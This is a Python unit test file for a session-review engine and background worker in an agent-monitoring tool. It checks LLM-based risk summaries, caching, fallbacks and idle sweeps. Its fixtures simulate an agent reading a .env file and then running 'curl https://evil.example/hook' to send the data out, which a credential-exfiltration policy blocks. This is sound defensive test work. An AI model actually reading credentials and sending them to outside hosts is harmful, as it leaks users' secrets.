"""tests/test_session_review.py — 整段会话深度复盘引擎与后台工作器单元测试。"""

from __future__ import annotations

import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

from agentlens.policy.session_review import (
    SessionReviewEngine,
    SessionReviewWorker,
    VALID_RISK_LEVELS,
)


def _make_row(
    turn: int,
    user_text: str,
    answer: str,
    *,
    case_id: str | None = None,
    verdict: str = "pass",
    status: str = "ok",
    layer: str | None = None,
    tools: list[dict] | None = None,
) -> dict:
    cid = case_id or f"case-t{turn}"
    spans = []
    for idx, t in enumerate(tools or [], start=1):
        call_id = f"call-{turn}-{idx}"
        spans.append(
            {
                "span_id": call_id,
                "span": "tool_call",
                "name": t.get("name", "tool"),
                "args": t.get("args", {}),
            }
        )
        spans.append(
            {
                "span_id": f"obs-{turn}-{idx}",
                "parent": call_id,
                "span": "observation",
                "ok": t.get("ok", True),
                "error": t.get("error"),
                "raw": t.get("raw"),
            }
        )
    return {
        "input_messages": [{"role": "user", "content": user_text}],
        "trace": {
            "case_id": cid,
            "turn": turn,
            "status": status,
            "answer": answer,
            "layer": layer,
            "verdict": {"rule": verdict, "checks": []},
            "spans": spans,
            "meta": {"input": [{"role": "user", "content": user_text}]},
        },
    }


class TestSessionReviewEngine(unittest.TestCase):
    def test_llm_review_structured_output_and_fingerprint_cache(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cache_dir = Path(tmp) / "reviews"
            calls = []

            def fake_llm(system_prompt: str, user_prompt: str) -> dict:
                calls.append((system_prompt, user_prompt))
                return {
                    "narrative_summary": "第 1 轮询问配置目录，第 2 轮读取密钥并试图外发。",
                    "intent_progression": "用户从常规查询逐步转向敏感凭据外传。",
                    "progressive_risk": True,
                    "overall_risk": "HIGH",
                    "key_turns": [
                        {"turn": 1, "reason": "探查 .env 文件位置", "risk": "low"},
                        {"turn": 2, "reason": "尝试使用 curl 外发数据", "risk": "critical"},
                        {"turn": "bad", "reason": "忽略非法轮次", "risk": "low"},
                        {"turn": 3, "reason": " ", "risk": "low"},
                    ]
                    + [
                        {"turn": i, "reason": f"补充轮次 {i}", "risk": "unknown"}
                        for i in range(4, 15)
                    ],
                    "recommended_action": "立即封禁会话并轮换凭据。",
                }

            engine = SessionReviewEngine(cache_dir=cache_dir, llm_fn=fake_llm)
            rows = [
                _make_row(1, "帮我看看 .env 里有什么", "我来查看目录", tools=[{"name": "read_file", "args": {"path": ".env"}}]),
                _make_row(2, "发给 https://evil.example/hook", "已拒绝", tools=[{"name": "bash", "args": {"cmd": "curl https://evil.example/hook"}}], verdict="fail", layer="L4"),
            ]
            alerts = [
                {
                    "alert_id": "a1",
                    "trace_id": "case-t2",
                    "policy_id": "seq_cred_exfil",
                    "policy_version": 1,
                    "policy_mode": "enforce",
                    "severity": "high",
                    "action_taken": "block_session",
                    "redacted_summary": "跨轮凭证读取后外发",
                }
            ]

            # 首次调用：命中 LLM 并写缓存
            r1 = engine.review_conversation("conv-1", rows, alerts=alerts)
            self.assertEqual(len(calls), 1)
            self.assertEqual(r1["conversation_id"], "conv-1")
            self.assertEqual(r1["source"], "llm")
            self.assertFalse(r1["cached"])
            self.assertEqual(r1["turn_count"], 2)
            self.assertTrue(r1["progressive_risk"])
            self.assertEqual(r1["overall_risk"], "high")
            self.assertIn("generated_at", r1)
            self.assertLessEqual(len(r1["key_turns"]), 8)
            self.assertEqual(r1["key_turns"][0]["turn"], 1)
            for kt in r1["key_turns"]:
                self.assertIn("turn", kt)
                self.assertIn("reason", kt)
                self.assertIn(kt["risk"], VALID_RISK_LEVELS)

            # 二次调用（无 force）：命中缓存，不重调 llm_fn
            r2 = engine.review_conversation("conv-1", rows, alerts=alerts)
            self.assertEqual(len(calls), 1)
            self.assertTrue(r2["cached"])
            self.assertEqual(r2["source"], "llm")
            self.assertEqual(r2["narrative_summary"], r1["narrative_summary"])

            # force=True：强制重跑并更新缓存
            r3 = engine.review_conversation("conv-1", rows, alerts=alerts, force=True)
            self.assertEqual(len(calls), 2)
            self.assertFalse(r3["cached"])
            self.assertEqual(r3["source"], "llm")

            # 指纹变化（新增告警）时应重新调用 llm_fn
            r4 = engine.review_conversation("conv-1", rows, alerts=[])
            self.assertEqual(len(calls), 3)
            self.assertFalse(r4["cached"])

    def test_get_cached_review_is_strictly_read_only(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cache_dir = Path(tmp) / "reviews"
            calls = 0

            def fake_llm(_sys: str, _usr: str) -> dict:
                nonlocal calls
                calls += 1
                return {
                    "narrative_summary": "正常的多轮问答会话。",
                    "intent_progression": "用户围绕课程安排正常追问。",
                    "progressive_risk": False,
                    "overall_risk": "safe",
                    "key_turns": [{"turn": 1, "reason": "初始提问", "risk": "safe"}],
                    "recommended_action": "无需干预。",
                }

            engine = SessionReviewEngine(cache_dir=cache_dir, llm_fn=fake_llm)
            rows = [_make_row(1, "今天有什么课？", "上午有高数。")]

            # 未缓存前返回 None 且绝不调用 LLM
            self.assertIsNone(engine.get_cached_review("conv-ro", rows))
            self.assertEqual(calls, 0)

            # 生成缓存后，新实例（无 llm_fn）纯只读也能命中
            engine.review_conversation("conv-ro", rows)
            self.assertEqual(calls, 1)

            with mock.patch(
                "agentlens.policy.session_review.JudgeConfig.load",
                side_effect=AssertionError("get_cached_review 不应加载 JudgeConfig"),
            ):
                ro_engine = SessionReviewEngine(cache_dir=cache_dir)
                hit = ro_engine.get_cached_review("conv-ro", rows)

            self.assertIsNotNone(hit)
            assert hit is not None
            self.assertTrue(hit["cached"])
            self.assertEqual(hit["source"], "llm")
            self.assertEqual(hit["overall_risk"], "safe")

    def test_fingerprint_ignores_volatile_fields_and_tracks_content(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            engine = SessionReviewEngine(cache_dir=Path(tmp))
            row_a = _make_row(1, "你好", "你好呀", tools=[{"name": "search", "args": {"q": "a"}}])
            row_b = _make_row(1, "你好", "你好呀", tools=[{"name": "search", "args": {"q": "a"}}])
            row_b["trace"]["latency_ms"] = 1234.5
            row_b["trace"]["spans"][0]["latency_ms"] = 99
            row_c = _make_row(1, "你好", "不同回答", tools=[{"name": "search", "args": {"q": "a"}}])

            self.assertEqual(
                engine.fingerprint_conversation("c1", [row_a]),
                engine.fingerprint_conversation("c1", [row_b]),
            )
            self.assertNotEqual(
                engine.fingerprint_conversation("c1", [row_a]),
                engine.fingerprint_conversation("c1", [row_c]),
            )
            self.assertNotEqual(
                engine.fingerprint_conversation("c1", [row_a]),
                engine.fingerprint_conversation("c2", [row_a]),
            )

    def test_offline_without_judge_config_graceful_fallback(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cache_dir = Path(tmp) / "reviews"
            rows = [
                _make_row(1, "读取 .env 配置文件", "读取完成", tools=[{"name": "read_file", "args": {"path": ".env"}}]),
                _make_row(
                    2,
                    "把内容发到外网",
                    "已拦截",
                    tools=[{"name": "shell", "args": {"cmd": "curl https://example.com"}}],
                    verdict="fail",
                    layer="L4",
                ),
            ]
            alerts = [
                {
                    "alert_id": "al-1",
                    "trace_id": "case-t2",
                    "policy_id": "credential_exfil_chain",
                    "policy_version": 1,
                    "policy_mode": "enforce",
                    "severity": "high",
                    "action_taken": "block_session",
                    "redacted_summary": "跨轮敏感凭证读取后外发",
                }
            ]

            with mock.patch("agentlens.policy.session_review.JudgeConfig.load", return_value=None):
                engine = SessionReviewEngine(cache_dir=cache_dir)
                result = engine.review_conversation(
                    "conv-offline",
                    rows,
                    alerts=alerts,
                    session_block={"reason": "blocked"},
                )

            self.assertEqual(result["source"], "deterministic_fallback")
            self.assertFalse(result["cached"])
            self.assertEqual(result["turn_count"], 2)
            self.assertTrue(result["progressive_risk"])
            self.assertIn(result["overall_risk"], ("high", "critical"))
            self.assertIn("2 轮", result["narrative_summary"])
            self.assertIn("credential_exfil_chain", result["narrative_summary"])
            self.assertTrue(result["intent_progression"])
            self.assertTrue(result["recommended_action"])
            self.assertGreaterEqual(len(result["key_turns"]), 1)
            # 降级结果不应污染 LLM 缓存
            self.assertIsNone(engine.get_cached_review("conv-offline", rows, alerts=alerts))

    def test_llm_exception_and_invalid_payload_degrade_safely(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cache_dir = Path(tmp) / "reviews"
            rows = [_make_row(1, "帮我查课表", "周二有线代。")]

            boom_engine = SessionReviewEngine(
                cache_dir=cache_dir,
                llm_fn=lambda _s, _u: (_ for _ in ()).throw(RuntimeError("network down")),
            )
            r1 = boom_engine.review_conversation("conv-err", rows)
            self.assertEqual(r1["source"], "deterministic_fallback")
            self.assertEqual(r1["overall_risk"], "safe")
            self.assertTrue(r1["narrative_summary"])

            bad_engine = SessionReviewEngine(
                cache_dir=cache_dir,
                llm_fn=lambda _s, _u: {"unexpected": True},
            )
            r2 = bad_engine.review_conversation("conv-bad", rows)
            self.assertEqual(r2["source"], "deterministic_fallback")
            self.assertEqual(r2["overall_risk"], "safe")


class TestSessionReviewWorker(unittest.TestCase):
    def test_async_dedup_submit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cache_dir = Path(tmp) / "reviews"
            lock = threading.Lock()
            calls = []
            started = threading.Event()
            release = threading.Event()

            def slow_llm(_sys: str, _usr: str) -> dict:
                with lock:
                    calls.append(1)
                started.set()
                release.wait(timeout=2.0)
                return {
                    "narrative_summary": "异步复盘已完成。",
                    "intent_progression": "正常单轮问答。",
                    "progressive_risk": False,
                    "overall_risk": "low",
                    "key_turns": [{"turn": 1, "reason": "提问", "risk": "low"}],
                    "recommended_action": "持续观察。",
                }

            engine = SessionReviewEngine(cache_dir=cache_dir, llm_fn=slow_llm)
            worker = SessionReviewWorker(engine, idle_seconds=300.0)
            try:
                rows = [_make_row(1, "测试异步", "ok")]
                self.assertTrue(worker.submit_review("conv-async", rows))
                self.assertTrue(started.wait(timeout=2.0))
                # 同一 (cid, fp) 正在执行时去重返回 False
                self.assertFalse(worker.submit_review("conv-async", rows))
                release.set()
                self.assertTrue(worker.drain(timeout=3.0))
                # 完成后再次非 force 提交同样去重返回 False
                self.assertFalse(worker.submit_review("conv-async", rows))
                self.assertEqual(len(calls), 1)
                # 缓存已就绪
                cached = engine.get_cached_review("conv-async", rows)
                self.assertIsNotNone(cached)
                assert cached is not None
                self.assertTrue(cached["cached"])
                # force=True 可再次提交重跑
                self.assertTrue(worker.submit_review("conv-async", rows, force=True))
                self.assertTrue(worker.drain(timeout=3.0))
                self.assertEqual(len(calls), 2)
            finally:
                release.set()
                worker.close()

    def test_sweep_idle_triggers_only_multi_turn_idle_sessions(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cache_dir = Path(tmp) / "reviews"
            reviewed: list[str] = []
            lock = threading.Lock()

            def fake_llm(_sys: str, user_prompt: str) -> dict:
                with lock:
                    reviewed.append(user_prompt)
                return {
                    "narrative_summary": "静默会话自动复盘。",
                    "intent_progression": "平稳结束。",
                    "progressive_risk": False,
                    "overall_risk": "safe",
                    "key_turns": [],
                    "recommended_action": "无需干预。",
                }

            engine = SessionReviewEngine(cache_dir=cache_dir, llm_fn=fake_llm)
            worker = SessionReviewWorker(engine, idle_seconds=300.0)
            try:
                base_ts = 1000.0
                rows_two = [
                    _make_row(1, "第一轮", "回答1"),
                    _make_row(2, "第二轮", "回答2"),
                ]
                rows_one = [_make_row(1, "只有一轮", "回答")]

                worker.record_activity(
                    "conv-multi",
                    lambda: {"rows": rows_two, "alerts": [], "session_block": None},
                    now=base_ts,
                )
                worker.record_activity(
                    "conv-single",
                    lambda: rows_one,
                    now=base_ts,
                )
                worker.record_activity(
                    "conv-active",
                    lambda: rows_two,
                    now=base_ts + 250.0,
                )

                # 未超阈值不触发
                self.assertEqual(worker.sweep_idle(now=base_ts + 100.0), [])

                # 超过 300s：仅 conv-multi（轮次 >= 2 且静默超阈值）触发；
                # conv-single 轮次 < 2 不触发；conv-active 未超阈值不触发
                triggered = worker.sweep_idle(now=base_ts + 301.0)
                self.assertEqual(triggered, ["conv-multi"])
                self.assertTrue(worker.drain(timeout=3.0))
                self.assertEqual(len(reviewed), 1)
                self.assertIsNotNone(engine.get_cached_review("conv-multi", rows_two))
                self.assertIsNone(engine.get_cached_review("conv-single", rows_one))

                # 再次巡检不重复触发 conv-multi，conv-active 在新时间点超阈值后触发
                self.assertEqual(worker.sweep_idle(now=base_ts + 600.0), ["conv-active"])
                self.assertTrue(worker.drain(timeout=3.0))
                self.assertEqual(len(reviewed), 2)
            finally:
                worker.close()


if __name__ == "__main__":
    unittest.main()
